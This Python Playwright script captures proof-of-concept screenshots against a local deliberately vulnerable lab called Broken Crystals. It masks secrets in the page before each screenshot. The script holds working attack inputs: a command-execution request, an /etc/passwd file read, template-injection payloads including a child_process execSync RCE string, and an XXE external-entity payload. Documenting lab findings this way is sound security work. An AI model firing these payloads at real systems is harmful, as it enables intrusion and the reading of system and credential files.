#!/usr/bin/env python3
"""Capture PoC screenshots for the Broken Crystals lab (local only)."""
import argparse
import sys
from pathlib import Path

from playwright.sync_api import sync_playwright

HERE = Path(__file__).resolve().parent
SHOTS = HERE / "screenshots"


MASK_JS = """() => {
  const patterns = [
    [/AIza[0-9A-Za-z_-]{35}/g, '[REDACTED_GOOGLE_KEY]'],
    [/postgres:\\/\\/[^\\s"'<>]+/g, 'postgres://[REDACTED]'],
    [/(password|passwd|secret|token|api[_-]?key)(\\s*[:=]\\s*)[^\\s,;<]+/gi,
     '$1$2[REDACTED]'],
  ];
  const mask = (root) => {
    const w = document.createTreeWalker(root, NodeFilter.SHOW_TEXT);
    let n;
    while ((n = w.nextNode())) {
      let t = n.nodeValue;
      for (const [re, rep] of patterns) t = t.replace(re, rep);
      if (t !== n.nodeValue) n.nodeValue = t;
    }
  };
  if (document.body) mask(document.body);
}"""


def mask_page(page):
    for frame in page.frames:
        try:
            frame.evaluate(MASK_JS)
        except Exception:  # noqa: BLE001
            pass


def save(page, name, full=True):
    mask_page(page)
    SHOTS.mkdir(exist_ok=True)
    path = SHOTS / name
    page.screenshot(path=str(path), full_page=full)
    print(f"wrote {path}")


def get_page(page, title, url):
    page.set_content(
        "<body style='font:14px system-ui;background:#101418;color:#e6edf3;"
        "padding:24px'><h2></h2><p id='meta'></p><iframe id='f' "
        "style='width:100%;height:220px;border:1px solid #30363d;"
        "background:#fff'></iframe></body>")
    page.evaluate(
        """({title, url}) => {
            document.querySelector('h2').textContent = title;
            document.getElementById('meta').textContent = 'GET ' + url;
            document.getElementById('f').src = url;
        }""", {"title": title, "url": url})
    page.wait_for_timeout(900)


def post_page(page, title, url, payload):
    page.set_content(
        "<body style='font:14px system-ui;background:#101418;color:#e6edf3;"
        "padding:24px'><h2></h2><p id='meta'></p><pre id='out' "
        "style='background:#0d1117;padding:12px;white-space:pre-wrap'>"
        "running…</pre></body>")
    page.evaluate(
        """async ({title, url, payload}) => {
            document.querySelector('h2').textContent = title;
            document.getElementById('meta').textContent =
              'POST ' + url + '  body=' + JSON.stringify(payload);
            const r = await fetch(url, {method:'POST',
              headers:{'Content-Type':'text/plain'}, body: payload});
            const text = await r.text();
            document.getElementById('out').textContent =
              'HTTP ' + r.status + '\\n\\n' + text;
        }""",
        {"title": title, "url": url, "payload": payload})


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--base", default="http://127.0.0.1:3000")
    args = ap.parse_args()

    with sync_playwright() as p:
        browser = p.chromium.launch(
            executable_path="/usr/bin/google-chrome", headless=True,
            args=["--no-sandbox", "--disable-dev-shm-usage"])
        page = browser.new_page(viewport={"width": 1400, "height": 1000})

        page.goto((HERE / "poc.html").as_uri())
        page.wait_for_timeout(800)
        save(page, "01-overview.png")

        page.goto((HERE / "poc-authz.html").as_uri())
        page.wait_for_timeout(500)
        save(page, "07-bola.png")

        get_page(page, "Direct command execution — /api/spawn",
                 f"{args.base}/api/spawn?command=id")
        save(page, "02-command-execution.png", full=False)

        get_page(page, "Arbitrary file read — /api/file",
                 f"{args.base}/api/file?path=/etc/passwd&type=text/plain")
        save(page, "03-arbitrary-file-read.png", full=False)

        post_page(page, "SSTI in /api/render — doT template evaluation",
                  f"{args.base}/api/render", "{{=7*7}}")
        page.wait_for_timeout(800)
        save(page, "04-ssti-math.png", full=False)

        rce = ('{{= global.process.mainModule.require("child_process")'
               '.execSync("id").toString() }}')
        post_page(page, "SSTI in /api/render — JavaScript execution",
                  f"{args.base}/api/render", rce)
        page.wait_for_timeout(800)
        save(page, "05-ssti-rce.png", full=False)

        xxe = ('<?xml version="1.0"?>\n'
               '<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>\n'
               '<foo>&xxe;</foo>')
        post_page(page, "XXE in /api/metadata — external entity file read",
                  f"{args.base}/api/metadata", xxe)
        page.wait_for_timeout(800)
        save(page, "06-xxe.png", full=False)

        browser.close()
    return 0


if __name__ == "__main__":
    sys.exit(main())
